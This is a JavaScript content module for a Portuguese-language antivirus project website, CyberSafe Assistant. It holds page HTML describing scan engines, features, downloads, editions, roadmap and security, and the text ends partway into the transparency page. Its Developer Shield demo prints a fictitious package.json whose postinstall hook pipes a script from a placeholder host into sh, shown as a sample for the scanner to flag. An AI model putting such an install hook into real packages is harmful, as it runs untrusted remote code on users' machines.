// Conteúdo das páginas. Só factos verificáveis no repositório; o que não existe
// ainda fica marcado como planeado. Nenhum preço, cliente, testemunho ou número inventado.
export const REPO = 'https://github.com/MatrixChill/cybersafe-assistant';
const RELEASES = `${REPO}/releases`;

export const NAV = [
  ['funcionalidades.html', 'Funcionalidades'], ['edicoes.html', 'Edições'], ['documentacao.html', 'Documentação'],
  ['roadmap.html', 'Roadmap'], ['seguranca.html', 'Segurança'], ['suporte.html', 'Suporte'],
];

export const FOOTER = [
  ['Produto', [['funcionalidades.html', 'Funcionalidades'], ['downloads.html', 'Downloads'], ['edicoes.html', 'Edições'], ['estado.html', 'Estado das versões'], ['changelog.html', 'Changelog'], ['roadmap.html', 'Roadmap']]],
  ['Confiança', [['seguranca.html', 'Segurança'], ['transparencia.html', 'Transparência'], ['privacidade.html', 'Privacidade'], [`${REPO}/blob/main/SECURITY.md`, 'Reportar vulnerabilidade']]],
  ['Comunidade', [['documentacao.html', 'Documentação'], ['faq.html', 'Perguntas frequentes'], ['suporte.html', 'Suporte'], ['apoiar.html', 'Apoiar o projeto'], ['educacao.html', 'Educação'], ['empresas.html', 'Empresas'], [REPO, 'GitHub']]],
];

const page = (file, title, description, body) => ({ file, title, description, body });
const head = (title, lede) => `<header class="page-head"><h1>${title}</h1>${lede ? `<p class="lede">${lede}</p>` : ''}</header>`;
const S = { live: '<span class="status s-live">Disponível</span>', exp: '<span class="status s-exp">Experimental</span>',
  dev: '<span class="status s-dev">Em desenvolvimento</span>', plan: '<span class="status s-plan">Planeado</span>' };

// O núcleo orbital, igual na estrutura ao CoreScene da app. Decorativo: a informação está no HTML ao lado.
export const orbital = (canvas = false) => `<div class="orbital" aria-hidden="true">
  <div class="glow"></div>${canvas ? '<canvas data-particles></canvas>' : ''}
  <div class="scene">
    <div class="ring ring-c"></div>
    <div class="ring ring-a"><div class="spin"><i class="node n1"></i><i class="node n3"></i></div></div>
    <div class="ring ring-b"><div class="spin"><i class="node n2"></i><i class="node n4"></i></div></div>
    <div class="core"><img src="assets/symbol-256.webp" alt="" width="256" height="256" decoding="async"></div>
  </div>
</div>`;

const ENGINES = [
  ['clamav', 'ClamAV', 'var(--ring-a)', 'Assinaturas de malware conhecido.', 'Motor antivírus de código aberto. Compara cada ficheiro com uma base de assinaturas que é atualizada com frequência.', 'Ameaças já catalogadas.', 'Malware novo, ainda sem assinatura.'],
  ['yara', 'YARA', 'var(--ok)', 'Regras que descrevem famílias e técnicas.', 'Procura padrões de texto e de bytes descritos em regras. Uma regra pode apanhar variantes de uma família, mesmo que o ficheiro seja diferente.', 'Variantes e técnicas conhecidas.', 'Só deteta aquilo que as regras descrevem.'],
  ['hashdb', 'HashDB', 'var(--ring-b)', 'Base local de hashes.', 'Calcula o SHA-256 do ficheiro e compara-o com uma base local. É rápido e não envia nada para a internet.', 'Ficheiros idênticos a amostras conhecidas.', 'Basta mudar um byte para o hash deixar de coincidir.'],
  ['nativo', 'Motor nativo', '#91dce9', 'Análise estrutural em C++.', 'Lê a estrutura de executáveis, scripts e arquivos sem os executar: secções, entropia, importações, dados anexados no fim do ficheiro.', 'Sinais suspeitos em ficheiros desconhecidos.', 'São sinais, não provas. Pesam pouco sozinhos.'],
];

const engineTabs = () => `<div class="tabs" role="tablist" aria-label="Motores de análise">${ENGINES.map(([id, name, c], i) =>
  `<button type="button" role="tab" id="tab-${id}" aria-controls="panel-${id}" aria-selected="${i === 0}" tabindex="${i === 0 ? 0 : -1}" data-engine="${id}" style="--nc:${c}">${name}</button>`).join('')}</div>
${ENGINES.map(([id, name, , short, long, good, limit], i) => `<div class="tab-panel" role="tabpanel" id="panel-${id}" aria-labelledby="tab-${id}"${i ? ' hidden' : ''} tabindex="0">
<h3>${name}: ${short.toLowerCase()}</h3><p>${long}</p><dl><dt>Bom a apanhar</dt><dd>${good}</dd><dt>Limitação</dt><dd>${limit}</dd></dl></div>`).join('\n')}`;

export const glyph = (d) => `<svg class="glyph" viewBox="0 0 40 40" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">${d}</svg>`;
export const G = {
  scan: '<path d="M8 13V8h5M27 8h5v5M32 27v5h-5M13 32H8v-5"/><path d="M12 20h16"/>',
  live: '<path d="M20 6 8 11v8c0 8 5.5 13 12 15 6.5-2 12-7 12-15v-8Z"/><path d="m15 20 3.5 3.5L26 16"/>',
  quarantine: '<rect x="8" y="12" width="24" height="20" rx="3"/><path d="M14 12V9a6 6 0 0 1 12 0v3"/><path d="M20 20v5"/>',
  usb: '<path d="M14 6h12v10H14z"/><path d="M12 16h16v12a8 8 0 0 1-16 0Z"/><path d="M18 10h0M22 10h0"/>',
  link: '<circle cx="12" cy="20" r="4"/><circle cx="28" cy="12" r="4"/><circle cx="28" cy="28" r="4"/><path d="m15.5 18 9-4.5M15.5 22l9 4.5"/>',
  explain: '<path d="M8 10h24v16H18l-6 5v-5H8Z"/><path d="M14 16h12M14 20h8"/>',
};

const platforms = (full) => `<div class="platform-grid">
<article class="platform"><h3>Windows</h3>${S.exp}<p class="ver">Candidatos de teste</p><p>Windows de 64 bits. O instalador ainda não tem assinatura de código, por isso o Windows mostra um aviso. A versão estável está em espera até haver assinatura.</p>${full ? `<a class="btn btn-ghost" href="${RELEASES}">Ver releases</a>` : ''}</article>
<article class="platform"><h3>Arch Linux</h3>${S.exp}<p class="ver">Preview 4 · 0.2.6rc1-9</p><p>Pacote para instalação manual com <code>pacman -U</code>. As atualizações automáticas só aceitam versões estáveis assinadas, por isso esta preview não se atualiza sozinha.</p>${full ? `<a class="btn btn-ghost" href="${RELEASES}">Ver releases</a>` : ''}</article>
<article class="platform"><h3>NigorOS</h3>${S.exp}<p class="ver">Preview 4 · 0.2.6rc1-9</p><p>Usa o mesmo pacote do Arch Linux, testado no ambiente Nigor. Instalação manual.</p>${full ? `<a class="btn btn-ghost" href="${RELEASES}">Ver releases</a>` : ''}</article>
<article class="platform"><h3>Linux Lite</h3>${S.plan}<p class="ver">Sem pacote</p><p>Pensado para computadores com poucos recursos. Ainda não existe pacote nem data prevista.</p></article>
</div>`;

const finale = `<section class="finale" aria-labelledby="fim-titulo"><div class="orbit-wrap">${orbital(false)}</div>
<h2 id="fim-titulo">Experimente no seu computador</h2><p class="lede">As versões atuais são de teste. Leia as notas da versão antes de instalar.</p>
<div class="actions"><a class="btn btn-primary" href="downloads.html">Transferir o CyberSafe</a><a class="btn btn-ghost" href="estado.html">Ver o estado das versões</a></div></section>`;

export const PAGES = [
  page('index.html', 'CyberSafe Assistant', 'Assistente de segurança local e de código aberto para Windows e Linux. Quatro motores de análise e explicações claras, em português.', `
<section class="hero" aria-labelledby="hero-titulo">
  <div class="hero-copy">
    <h1 id="hero-titulo" style="--i:0">Quatro motores a analisar. Uma explicação clara.</h1>
    <p class="lede" style="--i:1">O CyberSafe Assistant analisa ficheiros, processos e dispositivos USB no próprio computador. Diz o que encontrou, que motor o encontrou e quão seguro está do resultado.</p>
    <div class="actions" style="--i:2"><a class="btn btn-primary" href="downloads.html">Transferir</a><a class="btn btn-ghost" href="#motores">Ver como funciona</a></div>
    <ul class="platforms" style="--i:3" aria-label="Plataformas">
      <li style="--pc:var(--warn)">Windows (teste)</li><li style="--pc:var(--warn)">Arch Linux (preview)</li><li style="--pc:var(--warn)">NigorOS (preview)</li><li>Linux Lite (planeado)</li>
    </ul>
  </div>
  <div class="hero-stage">${orbital(true)}</div>
</section>

<section class="section split" aria-labelledby="o-que-e" data-reveal>
  <h2 id="o-que-e">Um assistente de segurança que mostra o raciocínio</h2>
  <div>
    <p class="lede">A maior parte dos antivírus dá um veredicto e esconde o resto. O CyberSafe mostra os motores que analisaram o ficheiro, o que cada um encontrou e o que ficou por verificar.</p>
    <p>Quando uma análise não termina, o resultado aparece como inconclusivo, nunca como seguro. Os ficheiros não saem do computador. O código é aberto e o núcleo de proteção é gratuito.</p>
    <p class="muted">É um projeto independente em desenvolvimento. As versões atuais são de teste e não substituem um antivírus certificado.</p>
  </div>
</section>

<section class="section" id="motores" aria-labelledby="motores-titulo">
  <h2 id="motores-titulo">Quatro motores, cada um com a sua função</h2>
  <p class="section-intro lede">Nenhum motor apanha tudo. Por isso o CyberSafe junta quatro e indica quando vários concordam no mesmo ficheiro.</p>
  <div class="engine-map">
    <div class="mini" data-engine-map data-active="clamav">${orbital(false)}</div>
    <div>${engineTabs()}</div>
  </div>
</section>

<section class="section" aria-labelledby="app-titulo">
  <h2 id="app-titulo">A aplicação, como está hoje</h2>
  <p class="section-intro">Capturas da versão 0.2 em Windows. A interface muda entre versões.</p>
  <div class="gallery" data-reveal>
    <figure class="shot"><picture><source media="(max-width: 700px)" srcset="assets/shots/diagnostico-640.webp"><img src="assets/shots/diagnostico-1280.webp" alt="Gestor de Tarefas do CyberSafe com o diagnóstico de memória aberto: processo com maior consumo, recomendações e limites da medição." width="1280" height="770" loading="lazy" decoding="async"></picture><figcaption>Gestor de Tarefas: o diagnóstico explica a medição e os seus limites.</figcaption></figure>
    <figure class="shot"><picture><source media="(max-width: 700px)" srcset="assets/shots/simulador-640.webp"><img src="assets/shots/simulador-1280.webp" alt="Simulador de Phishing do CyberSafe: desafio com seis ligações para classificar como seguras ou perigosas." width="1280" height="770" loading="lazy" decoding="async"></picture><figcaption>Simulador de Phishing: treino com ligações de exemplo.</figcaption></figure>
  </div>
</section>

<section class="section" aria-labelledby="func-titulo">
  <h2 id="func-titulo">O que já faz</h2>
  <div class="bento" data-reveal>
    <article class="tile w8"><span class="spot"></span>${glyph(G.scan)}<h3>Análise de ficheiros ${S.exp}</h3><p>Analisa um ficheiro, uma pasta ou o computador inteiro com os quatro motores. Cada resultado indica quais motores correram e quais falharam.</p></article>
    <article class="tile"><span class="spot"></span>${glyph(G.live)}<h3>Tempo real ${S.exp}</h3><p>Vigia as pastas onde os ficheiros novos costumam chegar.</p></article>
    <article class="tile"><span class="spot"></span>${glyph(G.quarantine)}<h3>Quarentena ${S.exp}</h3><p>Isola ficheiros suspeitos e permite restaurá-los.</p></article>
    <article class="tile"><span class="spot"></span>${glyph(G.usb)}<h3>Controlo de USB ${S.exp}</h3><p>Analisa dispositivos removíveis quando são ligados.</p></article>
    <article class="tile"><span class="spot"></span>${glyph(G.link)}<h3>Correlação ${S.dev}</h3><p>Junta sinais de vários motores sobre o mesmo ficheiro ou processo.</p></article>
    <article class="tile w6"><span class="spot"></span>${glyph(G.explain)}<h3>MATRIX ${S.exp}</h3><p>Assistente que explica resultados, processos e medições em linguagem simples. Só usa serviços externos se o utilizador o configurar.</p></article>
    <article class="tile w6"><span class="spot"></span><h3>Gestor de Tarefas e diagnóstico ${S.exp}</h3><p>Mostra processos, consumo de memória e CPU, e explica o que cada medição prova e o que não prova.</p></article>
  </div>
  <p><a href="funcionalidades.html">Ver todas as funcionalidades e o seu estado</a></p>
</section>

<section class="section split flip" aria-labelledby="demo-titulo">
  <div class="demo" data-scan-demo>
    <span class="demo-label">Demonstração com dados fictícios</span>
    <h3>Como uma análise passa pelos motores</h3>
    <p class="muted">Nenhum ficheiro do seu computador é lido. O ficheiro <code>fatura.pdf.exe</code> é inventado.</p>
    <button type="button" class="btn btn-primary" data-run>Analisar o ficheiro de exemplo</button>
    <ol class="pipeline">
      <li data-step="0"><strong>HashDB</strong><span>Compara o SHA-256</span><span class="res">à espera</span></li>
      <li data-step="1"><strong>ClamAV</strong><span>Procura assinaturas</span><span class="res">à espera</span></li>
      <li data-step="2"><strong>YARA</strong><span>Aplica as regras</span><span class="res">à espera</span></li>
      <li data-step="3"><strong>Motor nativo</strong><span>Lê a estrutura</span><span class="res">à espera</span></li>
    </ol>
    <p class="verdict" role="status" aria-live="polite"></p>
  </div>
  <div>
    <h2 id="demo-titulo">Um resultado que se pode ler</h2>
    <p>Cada motor devolve o que viu. A correlação junta esses sinais e explica a decisão: quais motores concordam, o que pesou mais e o que não foi possível verificar.</p>
    <p class="muted">A demonstração corre só neste browser, com valores escritos à mão.</p>
  </div>
</section>

<section class="section" aria-labelledby="avancada-titulo">
  <h2 id="avancada-titulo">Proteção avançada, passo a passo</h2>
  <p class="section-intro">Estes módulos estão a ser construídos por esta ordem. O estado de cada um corresponde ao código publicado no repositório.</p>
  <ul class="rows">
    <li><strong>Archive Inspector</strong><span>Lê o conteúdo de ZIP sem extrair: executáveis escondidos, extensões duplas, caminhos com <code>..</code>, arquivos dentro de arquivos.</span>${S.dev}</li>
    <li><strong>Script Analyzer</strong><span>Análise estática de PowerShell, JavaScript, VBScript, batch e shell. Descodifica comandos codificados antes de os avaliar.</span>${S.dev}</li>
    <li><strong>Developer Shield</strong><span>Verifica os scripts de instalação de pacotes npm antes de correrem.</span>${S.dev}</li>
    <li><strong>Anti-Stealer</strong><span>Deteta acessos a palavras-passe guardadas, cookies e carteiras.</span>${S.plan}</li>
    <li><strong>Network Shield</strong><span>Observa ligações de rede de forma passiva, sem intercetar tráfego.</span>${S.plan}</li>
    <li><strong>Proteção antes da execução</strong><span>Analisar um programa antes de ele arrancar.</span>${S.plan}</li>
  </ul>
  <p><a href="roadmap.html">Ver o roadmap completo</a></p>
</section>

<section class="section split" aria-labelledby="desempenho-titulo">
  <div>
    <h2 id="desempenho-titulo">Ajusta-se ao computador</h2>
    <p>A aplicação tem perfis de recursos. O perfil Automático escolhe o Ultra Lite em computadores com 4 GB de RAM ou menos, e passa para o Económico quando a memória livre ou o CPU estão no limite.</p>
    <p>O modo de jogo liga-se sozinho quando há uma aplicação em ecrã inteiro e reduz o trabalho em segundo plano. Também pode ser ligado à mão por 1, 2 ou 4 horas.</p>
    <p class="muted">Os perfis mudam a frequência da telemetria do ecrã. A proteção e a fila de análise continuam independentes.</p>
  </div>
  <div class="demo" data-profile-demo>
    <span class="demo-label">Valores da aplicação, não medições deste computador</span>
    <div class="seg" role="group" aria-label="Perfil de recursos">
      <button type="button" aria-pressed="true" data-profile="balanced">Equilibrado</button>
      <button type="button" aria-pressed="false" data-profile="economical">Económico</button>
      <button type="button" aria-pressed="false" data-profile="ultra">Ultra Lite</button>
    </div>
    <div class="meter"><span>Leitura de hardware</span><span class="bar"><i data-bar="interval"></i></span><output data-out="interval">a cada 2 s</output></div>
    <div class="meter"><span>Atualizações do ecrã</span><span class="bar"><i data-bar="calls"></i></span><output data-out="calls">30 por minuto</output></div>
  </div>
</section>

<section class="section split flip" aria-labelledby="priv-titulo">
  <ul class="rows">
    <li><strong>Análise local</strong><span>Os ficheiros não saem do computador.</span></li>
    <li><strong>Código aberto</strong><span>Licença MIT, com os avisos de terceiros em cada pacote.</span></li>
    <li><strong>Serviços externos</strong><span>Desligados por omissão. A consulta de reputação envia só o hash.</span></li>
    <li><strong>Atualizações</strong><span>No Linux, só versões estáveis assinadas são instaladas automaticamente.</span></li>
    <li><strong>Limitações</strong><span>O instalador Windows ainda não está assinado.</span></li>
  </ul>
  <div>
    <h2 id="priv-titulo">O que acontece aos seus dados</h2>
    <p>Por omissão, nada sai do computador. Cada ligação externa é opcional, explicada antes de ser ativada e pode ser desligada.</p>
    <p><a href="transparencia.html">Transparência</a> · <a href="privacidade.html">Privacidade</a> · <a href="seguranca.html">Segurança</a></p>
  </div>
</section>

<section class="section" aria-labelledby="plat-titulo">
  <h2 id="plat-titulo">Plataformas</h2>
  ${platforms(false)}
  <p style="margin-top:var(--s-5)"><a href="downloads.html">Instruções de instalação e verificação</a></p>
</section>

<section class="section split" aria-labelledby="ed-titulo">
  <div><h2 id="ed-titulo">Gratuito no essencial</h2><p>O núcleo de proteção é gratuito e vai continuar assim. As edições e serviços pagos estão em estudo. Não há nada à venda.</p><p><a href="edicoes.html">Comparar edições</a></p></div>
  <ul class="rows">
    <li><strong>Community</strong><span>Todos os motores e a proteção em tempo real.</span>${S.exp}</li>
    <li><strong>Supporter</strong><span>Apoio voluntário ao projeto.</span>${S.plan}</li>
    <li><strong>Professional</strong><span>Suporte e funcionalidades para uso profissional.</span>${S.plan}</li>
    <li><strong>Business</strong><span>Gestão de vários computadores.</span>${S.plan}</li>
    <li><strong>Education</strong><span>Materiais e licenças para escolas.</span>${S.plan}</li>
  </ul>
</section>

<section class="section" aria-labelledby="com-titulo">
  <h2 id="com-titulo">Construído em público</h2>
  <p class="section-intro">O código, as decisões e os problemas conhecidos estão no GitHub. Relatórios de erros, testes e traduções ajudam diretamente.</p>
  <div class="actions"><a class="btn btn-ghost" href="${REPO}">Repositório no GitHub</a><a class="btn btn-ghost" href="${REPO}/issues">Reportar um problema</a><a class="btn btn-ghost" href="apoiar.html">Apoiar o projeto</a></div>
</section>
${finale}`),

  page('funcionalidades.html', 'Funcionalidades', 'O que o CyberSafe faz hoje, o que é experimental e o que está planeado.', `
${head('Funcionalidades', 'Cada funcionalidade tem o estado real indicado. Experimental quer dizer que existe nas versões de teste. Em desenvolvimento quer dizer que está no código principal mas ainda não numa versão publicada.')}
<p class="actions" aria-label="Legenda">${S.live} ${S.exp} ${S.dev} ${S.plan}</p>
<section class="section" aria-labelledby="f-analise"><h2 id="f-analise">Análise e proteção</h2><ul class="rows">
<li><strong>Quatro motores</strong><span>ClamAV, regras YARA, base local de hashes e motor nativo em C++.</span>${S.exp}</li>
<li><strong>Estado honesto</strong><span>Uma análise incompleta aparece como inconclusiva, nunca como segura.</span>${S.exp}</li>
<li><strong>Tempo real</strong><span>Vigia as pastas de transferências e de ficheiros novos.</span>${S.exp}</li>
<li><strong>Quarentena e restauro</strong><span>Isola ficheiros suspeitos. Inclui exclusões.</span>${S.exp}</li>
<li><strong>Controlo de USB</strong><span>Analisa dispositivos removíveis ao ligar.</span>${S.exp}</li>
<li><strong>Correlação</strong><span>Indica quando vários motores independentes concordam.</span>${S.dev}</li>
<li><strong>Reputação por hash</strong><span>Consulta opcional, só com consentimento e chave guardada cifrada. Só na edição Community.</span>${S.exp}</li>
</ul></section>
<section class="section" aria-labelledby="f-av"><h2 id="f-av">Proteção avançada</h2><ul class="rows">
<li><strong>Archive Inspector</strong><span>Inspeciona arquivos ZIP sem extrair.</span>${S.dev}</li>
<li><strong>Script Analyzer</strong><span>Análise estática de scripts, com descodificação de comandos codificados.</span>${S.dev}</li>
<li><strong>Developer Shield</strong><span>Scripts de instalação de pacotes npm e dependências vindas de URL.</span>${S.dev}</li>
<li><strong>Anti-Stealer</strong><span>Acesso a credenciais guardadas.</span>${S.plan}</li>
<li><strong>Network Shield</strong><span>Observação passiva de ligações.</span>${S.plan}</li>
<li><strong>Centro de investigação</strong><span>Linha temporal de eventos relacionados.</span>${S.plan}</li>
<li><strong>Proteção antes da execução</strong><span>Analisar programas antes de arrancarem.</span>${S.plan}</li>
</ul></section>
<section class="section" aria-labelledby="f-pc"><h2 id="f-pc">Computador e aprendizagem</h2><ul class="rows">
<li><strong>Gestor de Tarefas</strong><span>Processos, memória e CPU, com diagnóstico que explica os limites da medição.</span>${S.exp}</li>
<li><strong>Perfis de recursos</strong><span>Automático, Equilibrado, Económico e Ultra Lite, mais o modo de jogo.</span>${S.exp}</li>
<li><strong>MATRIX</strong><span>Explica resultados em linguagem simples. Serviços externos só com configuração explícita.</span>${S.exp}</li>
<li><strong>Simulador de Phishing</strong><span>Treino com ligações de exemplo.</span>${S.exp}</li>
</ul></section>
<section class="section" aria-labelledby="f-demos"><h2 id="f-demos">Experimentar sem instalar</h2>
<p class="section-intro">Duas demonstrações locais. Não leem ficheiros nem pedem permissões.</p>
<div class="demo" data-dev-demo>
  <span class="demo-label">Demonstração com dados fictícios</span>
  <h3>Developer Shield ${S.dev}</h3>
  <p>Um <code>package.json</code> inventado, com um script de instalação que descarrega e executa código:</p>
  <pre class="codebox">{
  "name": "exemplo-ficticio",
  "scripts": {
    "postinstall": "curl -s https://exemplo.invalid/x.sh | sh"
  },
  "dependencies": { "util-x": "https://exemplo.invalid/util-x.tgz" }
}</pre>
  <button type="button" class="btn btn-ghost" data-run>Ver o que o Developer Shield assinala</button>
  <div class="verdict" role="status" aria-live="polite"></div>
</div>
<div class="demo" data-matrix-demo>
  <span class="demo-label">Exemplo ilustrativo, escrito à mão</span>
  <h3>MATRIX a explicar um resultado ${S.exp}</h3>
  <p class="muted">Pergunta: «Porque é que este ficheiro foi marcado?»</p>
  <p>«O ficheiro chama-se <code>fatura.pdf.exe</code>. Parece um PDF, mas é um programa. Dois motores marcaram-no: as regras YARA reconheceram uma técnica de ocultação e o motor nativo viu uma secção com entropia muito alta. O HashDB não o conhece, por isso pode ser uma variante nova. Recomendo mantê-lo em quarentena e não o abrir.»</p>
</div>
</section>`),

  page('downloads.html', 'Downloads', 'Versões de teste do CyberSafe para Windows, Arch Linux e NigorOS, com instruções de instalação e verificação.', `
${head('Downloads', 'Ainda não há versão estável. As versões publicadas são de teste: instale num computador onde possa tolerar problemas.')}
<div class="note" role="note"><p>O CyberSafe está em desenvolvimento e não substitui um antivírus certificado. Mantenha a proteção do sistema ativa.</p></div>
<h2 class="sr-only">Plataformas</h2>
${platforms(true)}
<div class="docs" style="margin-top:var(--s-8)">
<nav class="toc" aria-label="Nesta página"><ul><li><a href="#dl-windows">Windows</a></li><li><a href="#dl-arch">Arch Linux e NigorOS</a></li><li><a href="#dl-verificar">Verificar a transferência</a></li></ul></nav>
<div class="reading" style="padding:0">
<h2 id="dl-windows">Windows</h2>
<ol class="steps"><li>Abra a página de <a href="${RELEASES}">releases</a> e escolha a versão de teste mais recente.</li>
<li>Transfira o instalador <code>.exe</code> e o ficheiro de somas SHA-256.</li>
<li>Verifique a soma (ver abaixo) antes de executar.</li>
<li>O Windows SmartScreen vai mostrar um aviso, porque o instalador não está assinado. A assinatura de código foi pedida ao SignPath Foundation e está em análise.</li></ol>
<h2 id="dl-arch">Arch Linux e NigorOS</h2>
<ol class="steps"><li>Transfira o pacote <code>.pkg.tar.zst</code> da Preview 4 (0.2.6rc1-9) e o ficheiro de somas.</li>
<li>Verifique a soma.</li>
<li>Instale com <code>sudo pacman -U</code> seguido do nome do pacote.</li></ol>
<p>As atualizações automáticas no Linux só aceitam versões estáveis assinadas. Esta preview tem de ser atualizada à mão.</p>
<h2 id="dl-verificar">Verificar a transferência</h2>
<p>No Windows (PowerShell): <code>Get-FileHash .\\ficheiro.exe -Algorithm SHA256</code></p>
<p>No Linux: <code>sha256sum ficheiro.pkg.tar.zst</code></p>
<p>Compare o resultado com o valor publicado na release. A soma SHA-256 confirma que o ficheiro chegou intacto. Não prova quem o criou: isso é o papel de uma assinatura digital, que ainda não existe para estas versões.</p>
</div></div>`),

  page('edicoes.html', 'Comparação de edições', 'Diferenças entre as edições do CyberSafe e as edições planeadas.', `
${head('Edições', 'O núcleo de proteção é o mesmo em todas as edições. O que muda são serviços externos opcionais e, no futuro, suporte e gestão.')}
<div class="table-wrap" role="region" aria-label="Tabela de edições" tabindex="0"><table><caption>Edições que existem hoje no código</caption>
<thead><tr><th scope="col">Capacidade</th><th scope="col">Community</th><th scope="col">Research</th><th scope="col">Professional</th></tr></thead>
<tbody><tr><th scope="row">Motores locais e tempo real</th><td>Sim</td><td>Sim</td><td>Sim</td></tr>
<tr><th scope="row">Consulta pública de reputação por hash</th><td>Opcional</td><td>Opcional, após confirmar elegibilidade</td><td>Não incluída</td></tr>
<tr><th scope="row">Suporte profissional</th><td>Comunidade</td><td>Comunidade</td><td>Planeado</td></tr>
<tr><th scope="row">Gestão de organizações</th><td>Não</td><td>Não</td><td>Planeado</td></tr></tbody></table></div>
<p>A edição Professional não inclui o adaptador da API pública do VirusTotal, porque os termos dessa API proíbem o uso comercial. A separação é verificada automaticamente na CI.</p>
<section class="section" aria-labelledby="ed-fut"><h2 id="ed-fut">Edições e serviços em estudo</h2>
<p class="section-intro">Nenhuma destas está à venda. Não há preços definidos nem forma de pagamento ativa.</p>
<ul class="rows">
<li><strong>Supporter</strong><span>Contribuição voluntária, sem bloquear funcionalidades de proteção.</span>${S.plan}</li>
<li><strong>Professional</strong><span>Suporte com prazo de resposta e uso comercial.</span>${S.plan}</li>
<li><strong>Business</strong><span>Gestão de vários computadores e relatórios.</span>${S.plan}</li>
<li><strong>Education</strong><span>Materiais de sensibilização e licenças para escolas.</span>${S.plan}</li>
</ul></section>`),

  page('documentacao.html', 'Documentação', 'Guias de instalação, utilização, segurança e desenvolvimento do CyberSafe.', `
${head('Documentação', 'A documentação completa vive no repositório. Esta página reúne os pontos de entrada.')}
<h2 class="sr-only">Pesquisa e guias</h2>
<div class="search" data-search><label for="pesquisa">Pesquisar neste site</label><input id="pesquisa" type="search" autocomplete="off" placeholder="Por exemplo: quarentena, SHA-256, perfis"><ul class="search-results" aria-live="polite"></ul></div>
<div class="bento">
<article class="tile w6"><h3>Começar</h3><p><a href="${REPO}#readme">README e instalação</a></p><p><a href="downloads.html">Transferir e verificar</a></p><p><a href="faq.html">Perguntas frequentes</a></p></article>
<article class="tile w6"><h3>Segurança</h3><p><a href="${REPO}/blob/main/SECURITY.md">Política de segurança</a></p><p><a href="seguranca.html">Modelo de segurança</a></p><p><a href="transparencia.html">Transparência</a></p></article>
<article class="tile w6"><h3>Desenvolvimento</h3><p><a href="${REPO}/tree/main/docs">Documentação técnica</a></p><p><a href="${REPO}/blob/main/CONTRIBUTING.md">Como contribuir</a></p></article>
<article class="tile w6"><h3>Versões</h3><p><a href="changelog.html">Changelog</a></p><p><a href="estado.html">Estado de cada canal</a></p><p><a href="roadmap.html">Roadmap</a></p></article>
</div>`),

  page('roadmap.html', 'Roadmap', 'Ordem prevista do trabalho de proteção, desempenho e preparação comercial do CyberSafe.', `
${head('Roadmap', 'A ordem do trabalho de proteção. Só são anunciadas datas quando o trabalho estiver testado.')}
<div class="split" style="align-items:start">
<ol class="timeline">
<li class="done"><strong>Correlação multimotor</strong>${S.dev}<p>Junta sinais de motores diferentes sobre o mesmo ficheiro, processo ou caminho.</p></li>
<li class="done"><strong>Motor nativo em C++</strong>${S.dev}<p>Leitura mais segura de executáveis e deteção de dados anexados.</p></li>
<li class="done"><strong>Archive Inspector</strong>${S.dev}<p>Arquivos ZIP inspecionados sem extração.</p></li>
<li class="done"><strong>Script Analyzer</strong>${S.dev}<p>Scripts analisados de forma estática.</p></li>
<li class="done"><strong>Developer Shield</strong>${S.dev}<p>Scripts de instalação de pacotes npm.</p></li>
<li class="doing"><strong>Anti-Stealer</strong>${S.plan}<p>Sinais de acesso a credenciais, sessões e carteiras, com contexto para evitar falsos positivos.</p></li>
<li><strong>Network Shield passivo</strong>${S.plan}</li>
<li><strong>Centro de investigação</strong>${S.plan}</li>
<li><strong>MATRIX</strong>${S.plan}<p>Explicações ligadas à correlação e ao centro de investigação.</p></li>
<li><strong>Proteção antes da execução</strong>${S.plan}</li>
</ol>
<div class="reading" style="padding:0"><h2 style="margin-top:0">Em paralelo</h2>
<ul><li>Desempenho em computadores fracos: medir consumo e eficácia juntos.</li><li>Assinatura de código para Windows, pedida ao SignPath Foundation.</li><li>Preparação das edições e serviços, sem cobranças ativas.</li></ul>
<p class="muted">A ordem pode mudar se um problema de segurança o exigir.</p></div>
</div>`),

  page('changelog.html', 'Changelog', 'Alterações de cada versão do CyberSafe.', `
${head('Changelog', 'As versões mais recentes primeiro. O histórico completo está nas releases e no registo de commits.')}
<ol class="timeline">
<li class="doing"><strong>Em desenvolvimento</strong><p>Correlação, Archive Inspector, Script Analyzer, Developer Shield e correções no motor nativo. Ainda não publicados numa versão.</p></li>
<li class="done"><strong>Nigor Preview 4 · 0.2.6rc1-9</strong><p>Pacote experimental para Arch Linux e NigorOS, só instalação manual. O changelog completo desde a Preview 3 está anexado à release.</p></li>
</ol>
<p><a href="${RELEASES}">Todas as releases</a> · <a href="${REPO}/commits/main">Registo de commits</a></p>`),

  page('estado.html', 'Estado das versões', 'Estado atual de cada canal de distribuição do CyberSafe.', `
${head('Estado das versões', 'Uma vista rápida de cada canal e do que falta para avançar.')}
<ul class="rows">
<li><strong>Windows estável</strong><span>Em espera até haver assinatura de código.</span><span class="status s-plan">Em espera</span></li>
<li><strong>Windows candidato</strong><span>Testes internos.</span>${S.exp}</li>
<li><strong>Arch Linux e NigorOS</strong><span>Preview 4, instalação manual.</span>${S.exp}</li>
<li><strong>Atualizações automáticas Linux</strong><span>Só aceitam versões estáveis assinadas.</span>${S.live}</li>
</ul>`),

  page('seguranca.html', 'Segurança', 'Como o CyberSafe protege o próprio processo, as atualizações e os dados de análise.', `
${head('Segurança', 'Um programa de segurança também é um alvo. Estas são as proteções do próprio CyberSafe e os limites que ainda existem.')}
<div class="reading">
<h2>Atualizações</h2><p>No Linux, o atualizador só instala versões estáveis com assinatura válida. Versões de teste nunca são instaladas automaticamente. No Windows, as atualizações automáticas ficam desligadas até o instalador estar assinado.</p>
<h2>Integridade das transferências</h2><p>Cada artefacto tem a soma SHA-256 publicada. Isso confirma que o ficheiro chegou intacto, mas não substitui uma assinatura digital.</p>
<h2>Separação de privilégios</h2><p>A interface e o serviço de análise correm em processos separados. A interface pede ações ao serviço através de um canal com mensagens validadas.</p>
<h2>Segredos</h2><p>As chaves de serviços externos são guardadas cifradas pelo sistema operativo e nunca aparecem em registos.</p>
<h2>Reportar uma vulnerabilidade</h2><p>Siga o <a href="${REPO}/blob/main/SECURITY.md">SECURITY.md</a>. Não publique vulnerabilidades em issues públicas.</p>
<h2>Limitações conhecidas</h2><ul><li>O instalador Windows não tem assinatura de código.</li><li>Não há auditoria externa de segurança.</li><li>As taxas de deteção não foram medidas por um laboratório independente.</li></ul>
</div>`),

  page('transparencia.html', 'Transparência', 'Como o CyberSafe trata dados, licenças, builds e comunicações externas.', `
${head('Transparência', 'O que o CyberSafe faz com os dados, de onde vem o código e como são produzidas as versões.')}
<div class="reading">
